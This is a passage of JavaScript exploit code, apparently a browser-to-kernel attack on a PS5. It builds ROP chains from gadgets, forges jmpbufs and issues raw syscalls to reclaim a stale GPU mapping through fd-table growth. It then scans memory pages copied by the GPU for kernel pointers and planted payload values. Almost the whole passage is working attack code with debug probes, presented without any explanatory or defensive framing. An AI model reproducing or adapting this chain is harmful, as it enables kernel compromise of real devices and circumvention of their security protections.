    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1a8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1ac000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1b0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1b4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1b8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1bc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1c0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1c4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1c8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1cc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1d0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1d4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1d8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1dc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1e0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1e4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1e8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1ec000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1f0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1f4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1f8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1fc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);

    // mlock user-wiring, then mprotect CPU write (COW unwires old pages,
    // GPU protection bits stay 0x10 so GPU PTE is not refreshed).
    p12_frame(203, p12v_va, P12FD_VICTIM_SIZE, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v-mlock');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vMlL = stage_view.getUint32(RESULT_OFF, true);
    const p12vMlH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v-mlock', `res=0x${hex32(p12vMlH)}${hex32(p12vMlL)}`);
    if (p12vMlL !== 0 || p12vMlH !== 0) {
      verdict('P12V_MLOCK_FAIL|res=0x' + hex32(p12vMlH) + hex32(p12vMlL), 'fail');
      return;
    }

    p12_frame(74, p12v_va, P12FD_VICTIM_SIZE, 0x13);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v-mprotect-cow');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vMpL = stage_view.getUint32(RESULT_OFF, true);
    const p12vMpH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v-mprotect-cow', `res=0x${hex32(p12vMpH)}${hex32(p12vMpL)}`);
    if (p12vMpL !== 0 || p12vMpH !== 0) {
      verdict('P12V_MPROTECT_FAIL|res=0x' + hex32(p12vMpH) + hex32(p12vMpL), 'fail');
      return;
    }

    p12_frame(203, p12fdV2_va, P12FD_VICTIM_SIZE, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12vB-mlock');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vBMlL = stage_view.getUint32(RESULT_OFF, true), p12vBMlH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12vB-mlock', `res=0x${hex32(p12vBMlH)}${hex32(p12vBMlL)}`);
    if (p12vBMlL !== 0 || p12vBMlH !== 0) { verdict('P12VB_MLOCK_FAIL|res=0x' + hex32(p12vBMlH) + hex32(p12vBMlL), 'fail'); return; }

    p12_frame(74, p12fdV2_va, P12FD_VICTIM_SIZE, 0x13);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12vB-mprotect-cow');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12vBMpL = stage_view.getUint32(RESULT_OFF, true), p12vBMpH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12vB-mprotect-cow', `res=0x${hex32(p12vBMpH)}${hex32(p12vBMpL)}`);
    if (p12vBMpL !== 0 || p12vBMpH !== 0) { verdict('P12VB_MPROTECT_FAIL|res=0x' + hex32(p12vBMpH) + hex32(p12vBMpL), 'fail'); return; }

    // Pin this thread to an allowed userland CPU (CPU 9; cpuset mask is 16
    // bytes on PS5) so the shm page frees and the fd-table malloc stay on the
    // same per-CPU page queues. Without this the reclaim can miss.
    for (let i = 0; i < 16; i += 8) stage_write64(stage_view, p12_map_off + 0x800 + i, i === 0 ? 512n : 0n);
    p12_frame(488, 3, 1, 0xffffffffffffffffn, 16, stage.backing + p12_map_off + 0x800, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12fd-cpupin');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdPinL = stage_view.getUint32(RESULT_OFF, true), p12fdPinH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12fd-cpupin', `res=0x${hex32(p12fdPinH)}${hex32(p12fdPinL)}`);

    // ==== Session 100: fd-table reclaim of stale GPU victim via 2048-entry grow ====
    const p12fdU64 = (off) => BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
    const p12fdBuildDup = (count, srcFd) => {
      let pos = P12FD_CHAIN;
      const push = (v) => { stage_write64(stage_view, pos, v); pos += 8; };
      push(targets.pop_rax); push(41);
      for (let i = 0; i < count; i++) {
        push(targets.pop_rdi); push(srcFd); push(trampoline);
        if (i + 1 < count) { push(targets.pop_rax); push(41); }
      }
      push(targets.pop_rdi); push(stage.backing + RESULT_OFF);
      push(targets.store_rax);
      push(targets.pop_rdi); push(stage.backing + JMPBUF_ORIG);
      push(targets.ret); push(targets.longjmp_fn);
      return pos;
    };
    p12fdBuildDup(450, p12_shm_fd);
    forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
    probePreWait('p12fd-pre1'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdPre1L = stage_view.getUint32(RESULT_OFF, true), p12fdPre1H = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12fd-pre1', `last=0x${hex32(p12fdPre1H)}${hex32(p12fdPre1L)}`);
    p12fdBuildDup(450, p12_shm_fd);
    forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
    probePreWait('p12fd-pre2'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdPre2L = stage_view.getUint32(RESULT_OFF, true), p12fdPre2H = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12fd-pre2', `last=0x${hex32(p12fdPre2H)}${hex32(p12fdPre2L)}`);

    let p12fdPos = P12FD_CHAIN;
    const p12fdPush = (v) => { stage_write64(stage_view, p12fdPos, v); p12fdPos += 8; };
    // Pre-grow to fd 2047 before freeing victims; no active table allocations happen yet.
    p12fdBuildDup(500, p12_shm_fd);
    forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdG1L = stage_view.getUint32(RESULT_OFF, true), p12fdG1H = stage_view.getUint32(RESULT_OFF + 4, true);
    p12fdBuildDup(500, p12_shm_fd);
    forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdG2L = stage_view.getUint32(RESULT_OFF, true), p12fdG2H = stage_view.getUint32(RESULT_OFF + 4, true);
    // Land exactly on fd 2047 regardless of the page's open-fd offset, so the
    // next dup (after freeing the victims) allocates the 4096-entry fd table.
    const p12fdNeedGrow = 2047 - (p12fdG2L >>> 0);
    if (p12fdNeedGrow <= 0 || p12fdNeedGrow > 500) { verdict(`P12FD_PREGROW_OOR|g2=0x${hex32(p12fdG2H)}${hex32(p12fdG2L)}`, 'fail'); return; }
    p12fdBuildDup(p12fdNeedGrow, p12_shm_fd);
    forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdG3L = stage_view.getUint32(RESULT_OFF, true), p12fdG3H = stage_view.getUint32(RESULT_OFF + 4, true);
    // Free both 128-page donors (256 pages), let any deferred page frees
    // settle for 10 ms, then one dup allocates the active fd table out of the
    // freshly freed pages.
    stage_write64(stage_view, p12_ts_off, 0);
    stage_write64(stage_view, p12_ts_off + 8, 10000000);
    p12fdPos = P12FD_CHAIN;
    p12fdPush(targets.pop_rax); p12fdPush(480);
    p12fdPush(targets.pop_rdi); p12fdPush(p12v_fd);
    p12fdPush(targets.pop_rsi); p12fdPush(0);
    p12fdPush(trampoline);
    p12fdPush(targets.pop_rdi); p12fdPush(stage.backing + RESULT_OFF + 0x20);
    p12fdPush(targets.store_rax);
    p12fdPush(targets.pop_rax); p12fdPush(480);
    p12fdPush(targets.pop_rdi); p12fdPush(p12fdV2_fd);
    p12fdPush(targets.pop_rsi); p12fdPush(0);
    p12fdPush(trampoline);
    p12fdPush(targets.pop_rdi); p12fdPush(stage.backing + RESULT_OFF + 0x30);
    p12fdPush(targets.store_rax);
    p12fdPush(targets.pop_rax); p12fdPush(240);
    p12fdPush(targets.pop_rdi); p12fdPush(stage.backing + p12_ts_off);
    p12fdPush(targets.pop_rsi); p12fdPush(0);
    p12fdPush(trampoline);
    p12fdPush(targets.pop_rax); p12fdPush(41);
    p12fdPush(targets.pop_rdi); p12fdPush(p12_shm_fd);
    p12fdPush(trampoline);
    p12fdPush(targets.pop_rdi); p12fdPush(stage.backing + RESULT_OFF);
    p12fdPush(targets.store_rax);
    p12fdPush(targets.pop_rax); p12fdPush(6);
    p12fdPush(targets.pop_rdi); p12fdPush(p12v_fd);
    p12fdPush(trampoline);
    p12fdPush(targets.pop_rdi); p12fdPush(stage.backing + RESULT_OFF + 0x28);
    p12fdPush(targets.store_rax);
    // Keep p12fdV2_fd open so only p12v_fd's low fd is free before pipe2;
    // otherwise pipe2 takes both low fds and never lands in tgtFd.
    p12fdPush(targets.pop_rdi); p12fdPush(stage.backing + JMPBUF_ORIG);
    p12fdPush(targets.ret); p12fdPush(targets.longjmp_fn);
    forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + P12FD_CHAIN);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12fdFtBL = stage_view.getUint32(RESULT_OFF + 0x20, true), p12fdFtBH = stage_view.getUint32(RESULT_OFF + 0x24, true);
    const p12fdFtB2L = stage_view.getUint32(RESULT_OFF + 0x30, true), p12fdFtB2H = stage_view.getUint32(RESULT_OFF + 0x34, true);
    const p12fdClL = stage_view.getUint32(RESULT_OFF + 0x28, true), p12fdClH = stage_view.getUint32(RESULT_OFF + 0x2c, true);
    const p12fdLastBL = stage_view.getUint32(RESULT_OFF, true), p12fdLastBH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12fd-free-reclaim', `g1=0x${hex32(p12fdG1H)}${hex32(p12fdG1L)}|g2=0x${hex32(p12fdG2H)}${hex32(p12fdG2L)}|g3=0x${hex32(p12fdG3H)}${hex32(p12fdG3L)}|ftB=0x${hex32(p12fdFtBH)}${hex32(p12fdFtBL)}|ftB2=0x${hex32(p12fdFtB2H)}${hex32(p12fdFtB2L)}|lastB=0x${hex32(p12fdLastBH)}${hex32(p12fdLastBL)}|clB=0x${hex32(p12fdClH)}${hex32(p12fdClL)}`);

    // PAY0 = 0x020007ffffffffff, PAY1 = 0x0400000001fffff. Compare as
    // 32-bit halves so the hot scan loop allocates no BigInts (the BigInt
    // version churned ~2M cells and OOM-killed WebContent).
    const P12FD_PAY0_LO = 0xffffffff, P12FD_PAY0_HI = 0x020007ff;
    const P12FD_PAY1_LO = 0x001fffff, P12FD_PAY1_HI = 0x04000000;
    const p12fdScanPage = (base) => {
      let nz = 0, ptrs = 0, pays = 0, sample = '';
      let sampleOff = -1, sampleQ0 = 0n;
      for (let off = 0; off + 0x18 <= 0x1000; off += 8) {
        const q0lo = stage_view.getUint32(base + off, true);
        const q0hi = stage_view.getUint32(base + off + 4, true);
        const q8lo = stage_view.getUint32(base + off + 8, true);
        const q8hi = stage_view.getUint32(base + off + 12, true);
        const q10lo = stage_view.getUint32(base + off + 0x10, true);
        const q10hi = stage_view.getUint32(base + off + 0x14, true);
        if (q0lo !== 0 || q0hi !== 0 || q8lo !== 0 || q8hi !== 0 || q10lo !== 0 || q10hi !== 0) nz++;
        if (q8lo === P12FD_PAY0_LO && q8hi === P12FD_PAY0_HI && q10lo === P12FD_PAY1_LO && q10hi === P12FD_PAY1_HI) {
          pays++;
          if (!sample) {
            const q0 = BigInt(q0lo) | (BigInt(q0hi) << 32n);
            sample = '0x' + q0.toString(16) + '@0x' + off.toString(16);
            sampleOff = off; sampleQ0 = q0;
          }
        }
        if (q0hi >= 0xffff8000 && !(q0hi === 0xffffffff && q0lo === 0xffffffff)) ptrs++;
      }
      const qoff0 = p12fdU64(base);
      const qoff8 = p12fdU64(base + 8);
      return { nz, ptrs, pays, sample, qoff8, qoff0, sampleOff, sampleQ0 };
    };

    probePost('p12fd-grow2', `last=0x${hex32(p12fdLastBH)}${hex32(p12fdLastBL)}`);
    const p12fdScans = new Array(P12FD_TOTAL_PAGES);
    const p12fdPayPages = [];
    {
      p12_setup_gpu_copy(p12fdPageVa(0), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[0] = ss;
      if (ss.pays > 0) p12fdPayPages.push(0);
      probePost('p12fd-scan-progress', 'p=0|payPages=' + p12fdPayPages.length);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(1), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[1] = ss;
      if (ss.pays > 0) p12fdPayPages.push(1);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(2), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[2] = ss;
      if (ss.pays > 0) p12fdPayPages.push(2);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(3), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[3] = ss;
      if (ss.pays > 0) p12fdPayPages.push(3);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(4), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[4] = ss;
      if (ss.pays > 0) p12fdPayPages.push(4);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(5), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[5] = ss;
      if (ss.pays > 0) p12fdPayPages.push(5);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(6), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[6] = ss;
      if (ss.pays > 0) p12fdPayPages.push(6);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(7), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[7] = ss;
      if (ss.pays > 0) p12fdPayPages.push(7);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(8), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[8] = ss;
      if (ss.pays > 0) p12fdPayPages.push(8);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(9), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[9] = ss;
      if (ss.pays > 0) p12fdPayPages.push(9);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(10), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[10] = ss;
      if (ss.pays > 0) p12fdPayPages.push(10);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(11), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[11] = ss;
      if (ss.pays > 0) p12fdPayPages.push(11);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(12), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[12] = ss;
      if (ss.pays > 0) p12fdPayPages.push(12);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(13), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[13] = ss;
      if (ss.pays > 0) p12fdPayPages.push(13);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(14), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[14] = ss;
      if (ss.pays > 0) p12fdPayPages.push(14);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(15), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[15] = ss;
      if (ss.pays > 0) p12fdPayPages.push(15);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(16), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[16] = ss;
      if (ss.pays > 0) p12fdPayPages.push(16);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(17), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[17] = ss;
      if (ss.pays > 0) p12fdPayPages.push(17);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(18), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[18] = ss;
      if (ss.pays > 0) p12fdPayPages.push(18);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(19), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[19] = ss;
      if (ss.pays > 0) p12fdPayPages.push(19);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(20), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[20] = ss;
      if (ss.pays > 0) p12fdPayPages.push(20);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(21), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[21] = ss;
      if (ss.pays > 0) p12fdPayPages.push(21);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(22), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[22] = ss;
      if (ss.pays > 0) p12fdPayPages.push(22);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(23), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[23] = ss;
      if (ss.pays > 0) p12fdPayPages.push(23);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(24), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[24] = ss;
      if (ss.pays > 0) p12fdPayPages.push(24);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(25), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[25] = ss;
      if (ss.pays > 0) p12fdPayPages.push(25);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(26), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[26] = ss;
      if (ss.pays > 0) p12fdPayPages.push(26);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(27), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[27] = ss;
      if (ss.pays > 0) p12fdPayPages.push(27);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(28), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[28] = ss;
      if (ss.pays > 0) p12fdPayPages.push(28);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(29), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[29] = ss;
      if (ss.pays > 0) p12fdPayPages.push(29);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(30), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[30] = ss;
      if (ss.pays > 0) p12fdPayPages.push(30);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(31), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[31] = ss;
      if (ss.pays > 0) p12fdPayPages.push(31);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(32), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[32] = ss;
      if (ss.pays > 0) p12fdPayPages.push(32);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(33), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[33] = ss;
